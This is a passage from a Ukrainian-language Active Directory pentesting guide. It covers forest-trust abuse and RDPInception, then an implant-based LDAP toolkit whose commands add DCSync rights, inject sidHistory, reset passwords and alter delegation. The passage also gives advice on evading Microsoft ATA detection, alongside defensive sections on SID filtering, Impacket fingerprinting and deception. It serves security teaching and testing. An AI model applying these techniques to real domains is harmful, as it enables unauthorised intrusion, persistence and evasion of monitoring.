### <span class="translation-source-anchor" id="external-forest-domain---one-way-outbound"></span>Зовнішній домен лісу — одностороння (вихідна) довіра

```bash
Get-DomainTrust -Domain current.local

SourceName      : current.local   --> Current domain
TargetName      : external.local  --> Destination domain
TrustType       : WINDOWS_ACTIVE_DIRECTORY
TrustAttributes : FOREST_TRANSITIVE
TrustDirection  : Outbound        --> Outbound trust
WhenCreated     : 2/19/2021 10:15:24 PM
WhenChanged     : 2/19/2021 10:15:24 PM
```

У цьому сценарії **ваш домен** **надає довіру** певним **привілеям** для суб’єкта з **іншого домену**.

Однак коли **домену довіряє** домен, що надає довіру, довірений домен **створює користувача** з **передбачуваним ім’ям** , для якого **паролем слугує пароль довіреного домену**. Це означає, що можна **отримати доступ до користувача в домені, що надає довіру, щоб проникнути до довіреного домену** , дослідити його й спробувати підвищити привілеї:


{{#ref}}
external-forest-domain-one-way-outbound.md
{{#endref}}

Ще один спосіб скомпрометувати довірений домен — знайти [**довірений зв’язок SQL**](abusing-ad-mssql.md#mssql-trusted-links), створений у **протилежному напрямку** до довіри між доменами (таке трапляється нечасто).

Ще один спосіб скомпрометувати довірений домен — дочекатися на комп’ютері, де **користувач із довіреного домену може ввійти** через **RDP**. Потім зловмисник може впровадити код у процес сеансу RDP і звідти **отримати доступ до вихідного домену жертви** .\
Крім того, якщо **жертва підключила свій жорсткий диск**, з процесу **сеансу RDP** зловмисник міг би розмістити **бекдори** в **папці автозавантаження на жорсткому диску**. Ця техніка називається **RDPInception.**


{{#ref}}
rdp-sessions-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="domain-trust-abuse-mitigation"></span>Як протидіяти зловживанню довірою між доменами

### <span class="translation-source-anchor" id="sid-filtering"></span>**Фільтрація SID:**

- Ризик атак із використанням атрибута історії SID через довірчі відносини між лісами зменшується завдяки фільтрації SID, яка за замовчуванням увімкнена для всіх довірчих відносин між лісами. Це ґрунтується на припущенні, що довірчі відносини всередині лісу є безпечними, оскільки, відповідно до позиції Microsoft, межею безпеки є ліс, а не домен.
- Однак є нюанс: фільтрація SID може порушувати роботу застосунків і доступ користувачів, через що її іноді вимикають.

### <span class="translation-source-anchor" id="selective-authentication"></span>**Вибіркова автентифікація:**

- Для довірчих відносин між лісами вибіркова автентифікація гарантує, що користувачі з двох лісів не проходитимуть автентифікацію автоматично. Натомість для доступу користувачів до доменів і серверів у домені чи лісі, якому довіряють, потрібні явні дозволи.
- Важливо зазначити, що ці заходи не захищають від експлуатації доступного для запису контексту іменування Configuration (NC) або атак на обліковий запис довірчих відносин.

[**Докладніше про довірчі відносини між доменами на ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="ldap-based-ad-abuse-from-on-host-implants"></span>Зловживання AD через LDAP за допомогою імплантів на хості

[Колекція LDAP BOF](https://github.com/P0142/LDAP-Bof-Collection) повторно реалізує примітиви LDAP у стилі bloodyAD як x64 Beacon Object Files, що працюють повністю всередині імпланта на хості (наприклад, Adaptix C2). Оператори компілюють пакунок за допомогою `git clone https://github.com/P0142/ldap-bof-collection.git && cd ldap-bof-collection && make`, завантажують `ldap.axs`, а потім викликають `ldap <subcommand>` із beacon. Увесь трафік передається через поточний контекст безпеки входу в систему: LDAP (389) із підписуванням/шифруванням або LDAPS (636) з автоматичною довірою до сертифіката. Тож проксі socks і артефакти на диску не потрібні.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="implant-side-ldap-enumeration"></span>Перелічення LDAP на боці імпланта

- `get-users`, `get-computers`, `get-groups`, `get-usergroups` і `get-groupmembers` перетворюють короткі імена та шляхи OU на повні DN і вивантажують відповідні об’єкти.
- `get-object`, `get-attribute` і `get-domaininfo` отримують довільні атрибути (зокрема дескриптори безпеки), а також метадані лісу/домену з `rootDSE`.
- `get-uac`, `get-spn`, `get-delegation` і `get-rbcd` безпосередньо з LDAP надають дані про цілі для roasting-атак, налаштування делегування та наявні дескриптори [делегування з обмеженням на основі ресурсів](resource-based-constrained-delegation.md).
- `get-acl` і `get-writable --detailed` аналізують DACL, щоб вивести довірених суб’єктів, права (GenericAll/WriteDACL/WriteOwner/запис атрибутів) і спадкування, допомагаючи одразу визначити цілі для підвищення привілеїв через ACL.

```powershell
ldap get-users --ldaps
ldap get-computers -ou "OU=Servers,DC=corp,DC=local"
ldap get-writable --detailed
ldap get-acl "CN=Tier0,OU=Admins,DC=corp,DC=local"
```

### <span class="translation-source-anchor" id="ldap-write-primitives-for-escalation--persistence"></span>Примітиви запису LDAP для підвищення привілеїв і закріплення

- BOF для створення об’єктів (`add-user`, `add-computer`, `add-group`, `add-ou`) дають оператору змогу створювати нові суб’єкти або облікові записи комп’ютерів у будь-якому місці, де є права на OU. Команди `add-groupmember`, `set-password`, `add-attribute` і `set-attribute` дають змогу безпосередньо захопити контроль над цілями, щойно виявлено права запису властивостей.
- Команди для роботи з ACL, як-от `add-ace`, `set-owner`, `add-genericall`, `add-genericwrite` і `add-dcsync`, перетворюють права WriteDACL/WriteOwner для будь-якого об’єкта AD на скидання паролів, керування членством у групах, або права реплікації DCSync — без слідів PowerShell/ADSI на диску. Відповідні команди `remove-*` видаляють додані ACE.

### <span class="translation-source-anchor" id="delegation-roasting-and-kerberos-abuse"></span>Делегування, крадіжка квитків Kerberos і зловживання Kerberos

- `add-spn`/`set-spn` миттєво роблять скомпрометованого користувача вразливим до Kerberoasting; `add-asreproastable` (перемикач UAC) позначає його для AS-REP roasting без зміни пароля.
- Макроси делегування (`add-delegation`, `set-delegation`, `add-constrained`, `add-unconstrained`, `add-rbcd`) змінюють `msDS-AllowedToDelegateTo`, прапорці UAC або `msDS-AllowedToActOnBehalfOfOtherIdentity` із beacon-а, уможливлюючи сценарії атак із обмеженим/необмеженим делегуванням і RBCD та усуваючи потребу у віддаленому PowerShell або RSAT.

### <span class="translation-source-anchor" id="sidhistory-injection-ou-relocation-and-attack-surface-shaping"></span>Ін’єкція sidHistory, переміщення OU та формування поверхні атаки

- `add-sidhistory` впроваджує привілейовані SID в історію SID контрольованого принципала (див. [Ін’єкція SID-History](sid-history-injection.md)), забезпечуючи приховане успадкування доступу повністю через LDAP/LDAPS.
- `move-object` змінює DN/OU комп’ютерів або користувачів, даючи зловмиснику змогу перевести активи під делеговані права, перш ніж скористатися `set-password`, `add-groupmember` або `add-spn`. Див. [Переміщення OU та успадковані права](acl-persistence-abuse/#moving-an-object-into-inherited-ou-permissions), щоб дізнатися про дозволи на переміщення й перевірки успадкування.
- Команди видалення з чітко обмеженою сферою дії (`remove-attribute`, `remove-delegation`, `remove-rbcd`, `remove-uac`, `remove-groupmember` тощо) дають змогу швидко скасувати зміни після того, як оператор збере облікові дані або закріпиться в системі, мінімізуючи телеметрію.

## <span class="translation-source-anchor" id="ad---azure--azure---ad"></span>AD -> Azure і Azure -> AD


{{#ref}}
https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/azure-ad-connect-hybrid-identity/index.html
{{#endref}}

## <span class="translation-source-anchor" id="some-general-defenses"></span>Деякі загальні заходи захисту

[**Дізнайтеся більше про захист облікових даних тут.**](../stealing-credentials/credentials-protections.md)

### <span class="translation-source-anchor" id="defensive-measures-for-credential-protection"></span>**Заходи захисту облікових даних**

- **Обмеження для адміністраторів домену**: Рекомендується дозволяти адміністраторам домену входити лише на контролери домену, не використовуючи їх на інших вузлах.
- **Привілеї облікових записів служб**: Для забезпечення безпеки служби не слід запускати з привілеями адміністратора домену (DA).
- **Обмеження тривалості привілеїв**: Тривалість використання привілеїв DA для виконання завдань слід обмежувати. Це можна зробити так: `Add-ADGroupMember -Identity ‘Domain Admins’ -Members newDA -MemberTimeToLive (New-TimeSpan -Minutes 20)`
- **Захист від ретрансляції LDAP**: Перевірте журнали подій з ідентифікаторами 2889/3074/3075, а потім увімкніть підписування LDAP і прив’язування каналу LDAPS на контролерах домену та клієнтах, щоб блокувати спроби атак типу «людина посередині»/ретрансляції LDAP.

{{#ref}}
ldap-signing-and-channel-binding.md
{{#endref}}

### <span class="translation-source-anchor" id="protocol-level-fingerprinting-of-impacket-activity"></span>Виявлення активності Impacket на рівні протоколу

Якщо ви хочете виявляти поширені методи атак на AD, **не покладайтеся лише на артефакти, якими керує оператор** , як-от перейменовані виконувані файли, назви служб, тимчасові пакетні файли чи шляхи до вихідних даних. Визначте базові характеристики формування легітимними клієнтами Windows трафіку [Kerberos](kerberos-authentication.md), [NTLM](../ntlm/README.md), SMB, LDAP, DCE/RPC і WMI, а потім шукайте **особливості реалізації** , що зберігаються навіть після редагування оператором файлів `psexec.py`, `wmiexec.py`, `dcomexec.py`, `atexec.py` або `ntlmrelayx.py`.<sup>[[8]](#references)</sup>

- **Окремі ознаки з високою достовірністю** (після перевірки за вашими власними базовими характеристиками):
  - Автентифікація DCE/RPC із використанням `auth_context_id = 79231 + ctx_id`
  - Заповнення доповнення автентифікації DCE/RPC значенням `0xff`
  - LDAP-зв’язування Kerberos, у яких необроблений Kerberos `AP-REQ` безпосередньо міститься в SPNEGO `mechToken`
  - Запити узгодження SMB2/3 зі значеннями `ClientGuid`, схожими на ASCII
  - WMI `IWbemLevel1Login::NTLMLogin` із нестандартним простором імен `//./root/cimv2`
  - Жорстко задані значення nonce Kerberos
- **Краще використовувати як ознаки кореляції/оцінювання**:
  - Розріджені або дубльовані списки типів шифрування Kerberos, незвичні/відсутні `PA-DATA` або порядок типів шифрування в TGS-REQ, що відрізняється від нативного Windows
  - Повідомлення NTLM Type 1 без інформації про версію або повідомлення Type 3 з порожніми іменами вузлів
  - Необроблений NTLMSSP, переданий через DCE/RPC замість SPNEGO, відсутність трейлерів перевірки DCE/RPC або невідповідність OID SPNEGO/Kerberos
  - Кілька таких ознак від одного вузла/користувача/сеансу/часового проміжку значно вагоміші за будь-яке окреме слабке поле
- **Використовуйте як додаткові дані, а не для окремих сповіщень**:
  - Типові імена файлів, шляхи виведення даних, випадкові імена служб, тимчасові імена пакетних файлів, типові імена облікових записів комп’ютерів і специфічні для інструментів рядки HTTP/WebDAV/RDP/MSSQL
  - Оператори можуть легко їх змінити, тому їх найкраще використовувати для пояснення підозрілості кластера, виявленого між протоколами
- **Операційні примітки**:
  - Для деяких із цих сигналів потрібен розшифрований трафік, [аналіз PCAP/Zeek](../../generic-methodologies-and-resources/basic-forensic-methodology/pcap-inspection/README.md), ETW або видимість на стороні служби
  - Перш ніж перетворювати їх на сповіщення, перевірте їх на клієнтах Samba/Linux, пристроях і застарілому програмному забезпеченні
  - Переводьте виявлення з додаткових даних до пошуку загроз, а потім до сповіщень, у міру зростання впевненості у вихідному рівні

### <span class="translation-source-anchor" id="implementing-deception-techniques"></span>**Впровадження методів обману**

- Впровадження обману передбачає встановлення пасток, як-от підставних користувачів або комп’ютерів, із такими властивостями, як паролі, термін дії яких не спливає, або позначення як Trusted for Delegation. Детальний підхід передбачає створення користувачів із певними правами або додавання їх до груп із високими привілеями.<sup>[[2]](#references)</sup>
- Практичний приклад передбачає використання таких інструментів: `Create-DecoyUser -UserFirstName user -UserLastName manager-uncommon -Password Pass@123 | DeployUserDeception -UserFlag PasswordNeverExpires -GUID d07da11f-8a3d-42b6-b0aa-76c962be719a -Verbose`
- Докладніше про розгортання методів обману можна дізнатися в [Deploy-Deception на GitHub](https://github.com/samratashok/Deploy-Deception).

### <span class="translation-source-anchor" id="identifying-deception"></span>**Виявлення обману**

- **Для об’єктів користувачів**: до підозрілих ознак належать нетиповий ObjectSID, рідкісні входи в систему, дати створення та мала кількість невдалих спроб введення пароля.
- **Загальні ознаки**: порівняння атрибутів потенційних підставних об’єктів зі справжніми може виявити невідповідності. Такі інструменти, як [HoneypotBuster](https://github.com/JavelinNetworks/HoneypotBuster), можуть допомогти виявити подібний обман.

### <span class="translation-source-anchor" id="bypassing-detection-systems"></span>**Обхід систем виявлення**

- **Обхід виявлення Microsoft ATA**:
  - **Перелік користувачів**: Щоб уникнути виявлення ATA, не виконуйте перерахування сеансів на контролерах домену.
  - **Імітація особи за квитком**: Використання ключів **aes** для створення квитків допомагає уникнути виявлення, оскільки не відбувається перехід на NTLM.
  - **Атаки DCSync**: Рекомендується виконувати атаку не з контролера домену, щоб уникнути виявлення ATA, оскільки безпосередній запуск із контролера домену спричинить сповіщення.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Посібник з атак на довірчі відносини доменів](https://blog.harmj0y.net/redteaming/a-guide-to-attacking-domain-trusts/)
- [2] [Підроблення довірчих відносин для обману в Active Directory](https://www.labofapenetrationtester.com/2018/10/deploy-deception.html)
- [3] [Від адміністратора домену до адміністратора підприємства](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/child-domain-da-to-ea-in-parent-domain)
- [4] [Збірка LDAP BOF – внутрішньопам’ятковий інструментарій LDAP для експлуатації Active Directory](https://github.com/P0142/LDAP-Bof-Collection)
- [5] [TrustedSec – Holy Shuck! Перетворення хешів NTLM на словник](https://trustedsec.com/blog/holy-shuck-weaponizing-ntlm-hashes-as-a-wordlist)
- [6] [CTF Barbhack 2025 (лабораторія NetExec AD) – Пірати](https://0xdf.gitlab.io/2026/01/29/barbhack-2025-ctf.html)
- [7] [Hashcat](https://github.com/hashcat/hashcat)
- [8] [ThatTotallyRealMyth/Impacket-IoCs – аналіз Impacket](https://github.com/ThatTotallyRealMyth/Impacket-IoCs)
- [9] [rub-softsec/onelogon - Onelogon: захоплення облікових записів Active Directory через Netlogon](https://github.com/rub-softsec/onelogon)
- [10] [Microsoft - Як керувати змінами в підключеннях захищеного каналу Netlogon, пов’язаними з CVE-2020-1472](https://support.microsoft.com/en-us/topic/how-to-manage-the-changes-in-netlogon-secure-channel-connections-associated-with-cve-2020-1472-f7e8cc17-0309-1d6a-304e-5ba73cd1a11e)
- [11] [Подорож у світ забутих інтерфейсів Null Session і MS-RPC](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)
- [12] [Фільтр SID як межа безпеки між доменами? (Частина 4) - дослідження обходу фільтрації SID](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [13] [Фільтр SID як межа безпеки між доменами? (Частина 5) - атака на довірчі відносини Golden GMSA: від дочірнього домену до батьківського](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-5)
- [14] [Фільтр SID як межа безпеки між доменами? (Частина 6) - атака на довірчі відносини через зміну схеми: від дочірнього домену до батьківського](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-6)
- [15] [Від DA до EA за допомогою ESC5](https://specterops.io/blog/2023/05/16/from-da-to-ea-with-esc5/)
- [16] [Підвищення привілеїв від адміністраторів дочірнього домену до адміністраторів підприємства за 5 хвилин шляхом зловживання AD CS: продовження](https://www.pkisolutions.com/escalating-from-child-domains-admins-to-enterprise-admins-in-5-minutes-by-abusing-ad-cs-a-follow-up/)
- [17] [Козир у рукаві: створення бекдорів DACL в Active Directory](https://specterops.io/assets/resources/an_ace_up_the_sleeve.pdf)
- [18] [Вихідний код модуля pre2k NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/pre2k.py)
- [19] [Схема Microsoft AD — атрибут msDS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [20] [0xdf — HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)
{{#include ../../banners/hacktricks-training.md}}
